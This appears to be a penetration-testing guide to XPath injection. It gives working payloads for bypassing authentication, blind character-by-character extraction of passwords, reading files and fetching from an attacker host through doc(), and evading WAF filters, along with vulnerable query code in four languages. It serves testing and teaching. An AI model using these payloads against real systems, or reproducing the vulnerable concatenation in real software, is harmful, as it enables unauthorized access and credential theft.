# XPath Injection

> **OWASP Mapping:** WSTG-INPV-09 — Testing for XPath Injection
> **OWASP Top 10:** A03:2021 — Injection
> **CWE:** CWE-643
> **Detection Risk:** Medium
> **Impact Risk:** High

---

## Strategic Overview

XPath injection targets applications that use XPath queries to navigate XML data stores. Unlike SQL injection, XPath operates on XML documents rather than relational databases, but the fundamental concept is identical: user input modifies the intended query structure.

XPath injection is most commonly found in applications that authenticate against XML files, parse XML configuration, or use XML as a data store. While less common than SQLi (since XML data stores are less prevalent), when present it provides access to the entire XML document since XPath has no access control equivalent to database permissions.

A critical advantage for attackers is that XPath has a standardized syntax across implementations — unlike SQL, which varies by database vendor. This means a single set of payloads works universally.

## Technical Deep-Dive

### XPath Query Fundamentals

XPath queries navigate XML document trees using path expressions:

```xml
<!-- Example XML data store (users.xml) -->
<users>
  <user>
    <username>admin</username>
    <password>s3cretP@ss</password>
    <role>administrator</role>
    <email>admin@corp.local</email>
  </user>
  <user>
    <username>john</username>
    <password>john123</password>
    <role>user</role>
    <email>john@corp.local</email>
  </user>
  <user>
    <username>jane</username>
    <password>jane456</password>
    <role>manager</role>
    <email>jane@corp.local</email>
  </user>
</users>
```

Common XPath queries:

```xpath
/users/user[username='admin']                        -- Select admin user node
/users/user[username='admin' and password='test']    -- Authentication query
/users/user[username='admin']/email                  -- Select admin's email
//user[contains(username,'adm')]                     -- Search with partial match
```

### Authentication Bypass

#### Tautology Injection

A vulnerable authentication query:

```xpath
/users/user[username='USER_INPUT' and password='PASS_INPUT']
```

**Injection payloads:**

```
# Username field — close the predicate and add always-true condition
' or '1'='1
' or 'a'='a
' or ''='

# Result:
/users/user[username='' or '1'='1' and password='anything']
# Returns first user (usually admin)

# Both fields:
# Username: ' or '1'='1
# Password: ' or '1'='1
# Result:
/users/user[username='' or '1'='1' and password='' or '1'='1']
# Returns all users

# Comment-style truncation (works in some implementations)
# Username: admin' or '1'='1' or '1'='1
# Password: anything
# Result:
/users/user[username='admin' or '1'='1' or '1'='1' and password='anything']
# OR takes precedence in some parsers
```

#### Specific User Targeting

```
# Authenticate as admin regardless of password
# Username: admin' or '1'='1
# Password: anything

# Result:
/users/user[username='admin' or '1'='1' and password='anything']
# The OR makes the first condition always true for admin

# Alternative — close predicate and ignore password
# Username: admin']/*[1]/a]|/users/user[username='admin
# This is context-dependent and may need adjustment
```

#### Position-Based Access

```
# Access specific user by position
# Username: '][position()=1] | /users/user[username='x
# Gets first user

# Username: '][position()=2] | /users/user[username='x
# Gets second user
```

### Data Extraction

#### Extracting Node Names

When you do not know the XML structure:

```
# Determine root element name
' or name(/*)='users' or 'a'='b

# Determine child element names
' or name(//*)='user' or 'a'='b

# Count child nodes
' or count(/users/user)=3 or 'a'='b
' or count(/users/user)>2 or 'a'='b

# Get child element name by position
' or name(/users/user[1]/child::*[1])='username' or 'a'='b
' or name(/users/user[1]/child::*[2])='password' or 'a'='b
' or name(/users/user[1]/child::*[3])='role' or 'a'='b
```

#### Extracting Node Values

```
# Check if value starts with specific character (boolean blind)
' or substring(/users/user[1]/password,1,1)='s' or 'a'='b

# Check second character
' or substring(/users/user[1]/password,2,1)='3' or 'a'='b

# Check string length
' or string-length(/users/user[1]/password)=10 or 'a'='b
' or string-length(/users/user[1]/password)>8 or 'a'='b

# Extract value character by character (automate with Intruder)
# Position 1: ' or substring(/users/user[1]/password,1,1)='a' or 'a'='b
# Position 2: ' or substring(/users/user[1]/password,1,1)='b' or 'a'='b
# ... continue through charset
```

#### Extracting Full Subtrees

```
# If the application reflects query results:
'] | //user | /users/user[username='nonexistent

# This may return all user nodes depending on how results are processed
```

### Blind XPath Injection

When the application only shows boolean responses (e.g., login success/failure):

#### Boolean Extraction Methodology

```
# Step 1: Confirm injection
' or '1'='1           --> True response
' or '1'='2           --> False response

# Step 2: Determine document structure
# Count root children
' or count(/*)=1 or 'a'='b          --> True (one root element)
' or count(//*)>10 or 'a'='b        --> True/False (total elements)

# Root element name — character by character
' or substring(name(/*),1,1)='u' or 'a'='b
' or substring(name(/*),1,2)='us' or 'a'='b
# Continue: users

# First child name
' or substring(name(/*/*[1]),1,1)='u' or 'a'='b
# Continue: user

# First grandchild name
' or substring(name(/*/*/*[1]),1,1)='u' or 'a'='b
# Continue: username

# Step 3: Extract values
' or substring(/*/*/*[1],1,1)='a' or 'a'='b     --> admin

# Step 4: Iterate through all records
' or substring(/users/user[2]/password,1,1)='j' or 'a'='b
' or substring(/users/user[3]/password,1,1)='j' or 'a'='b
```

#### Optimization with Binary Search

```
# Use comparison operators for faster extraction
# Instead of testing each character:

# Is first char > 'm' (ASCII 109)?
' or substring(/users/user[1]/password,1,1)>'m' or 'a'='b
# True -> test > 's', False -> test > 'f'
# Continue binary search to narrow down

# Or use string comparison
' or /users/user[1]/password > 'r' or 'a'='b
```

### XPath 2.0 Specific Attacks

XPath 2.0 introduces additional functions that expand the attack surface:

```xpath
-- String manipulation
' or matches(/users/user[1]/password, '^s3cr') or 'a'='b
' or lower-case(/users/user[1]/role)='administrator' or 'a'='b
' or contains(/users/user[1]/email,'admin') or 'a'='b

-- Regular expressions (more powerful than substring)
' or matches(/users/user[1]/password, '^[a-z]') or 'a'='b
' or matches(/users/user[1]/password, '^s[0-9]') or 'a'='b

-- Type casting
' or xs:integer(string-length(/users/user[1]/password))=10 or 'a'='b

-- Tokenize for word extraction
' or tokenize(/users/user[1]/email, '@')[2]='corp.local' or 'a'='b

-- doc() function — access external XML files (if permitted)
' or doc('file:///etc/passwd') or 'a'='b
' or doc('http://attacker.com/xxe.xml') or 'a'='b
```

### Numeric Context Injection

When user input is used as a numeric value without quotes:

```xpath
<!-- Query: /products/product[price > USER_INPUT] -->

# Injection:
0] | /users/user | /products/product[price > 999999

# Or to extract data:
0 or count(/users/user)>0 or 0
```

### XPath in Different Languages

#### PHP

```php
// Vulnerable code
$query = "/users/user[username='" . $_POST['user'] . "']";
$result = $xml->xpath($query);

// Also vulnerable via SimpleXML
$users = simplexml_load_file('users.xml');
$result = $users->xpath("//user[username='{$_POST['user']}']");
```

#### Java

```java
// Vulnerable code
String query = "/users/user[username='" + request.getParameter("user") + "']";
XPath xpath = XPathFactory.newInstance().newXPath();
NodeList result = (NodeList) xpath.evaluate(query, document, XPathConstants.NODESET);
```

#### Python (lxml)

```python
# Vulnerable code
query = f"/users/user[username='{request.form['user']}']"
result = tree.xpath(query)
```

#### .NET

```csharp
// Vulnerable code
string query = "/users/user[username='" + Request["user"] + "']";
XmlNodeList nodes = doc.SelectNodes(query);
```

### Burp Suite Integration

- **Repeater:** Manual XPath injection testing
  - Send authentication requests with tautology payloads
  - Compare response lengths/content for boolean blind extraction
  - Test both single-quote and double-quote contexts
- **Intruder:**
  - Sniper mode for character-by-character blind extraction
  - Payload: character set for each position in the target value
  - Grep Match: identify true/false indicators in responses
  - Pitchfork mode: incrementing position + character charset
- **Scanner:** Active scan includes basic XPath injection checks
- **Logger++:** Filter and analyze responses to identify boolean differences

### Automated Extraction Script Approach

For Burp Intruder blind extraction:

1. Identify true/false indicators in responses (length, content, status code)
2. Configure Sniper attack with position on the test character:
   ```
   ' or substring(/users/user[1]/password,1,1)='PAYLOAD' or 'a'='b
   ```
3. Payload: `a-z, A-Z, 0-9, special characters`
4. Grep Match on true indicator
5. Record matched character, increment substring position, repeat

For each position, update the known prefix and test the next character.

## Detection & Mitigation Awareness

**Detection indicators:**
- Input validation rules checking for XPath special characters (`'`, `"`, `/`, `[`, `]`, `|`)
- Application error logs showing XPath syntax errors
- WAF rules matching XPath function names (substring, count, string-length)
- Anomaly detection on input length or character distribution

**Evasion considerations:**
- Double encoding of special characters
- Unicode variations of quote characters
- If single quotes are filtered, try double-quote context
- Numeric context injection avoids quote characters entirely
- XPath 2.0 functions may not be in WAF signatures

## Cross-References

- [XXE — XML External Entity Injection](../08-server-side-attacks/xxe.md) — Related XML attack vector, often found in same applications
- [SQL Injection](sql-injection.md) — Analogous injection technique for relational databases
- [LDAP Injection](ldap-injection.md) — Similar filter injection in directory services

## References

- OWASP Testing Guide: WSTG-INPV-09 - Testing for XPath Injection
- PayloadsAllTheThings: XPath Injection
- W3C XPath Specification: https://www.w3.org/TR/xpath/
- Blind XPath Injection (Amit Klein whitepaper)
- HackTricks: XPath Injection
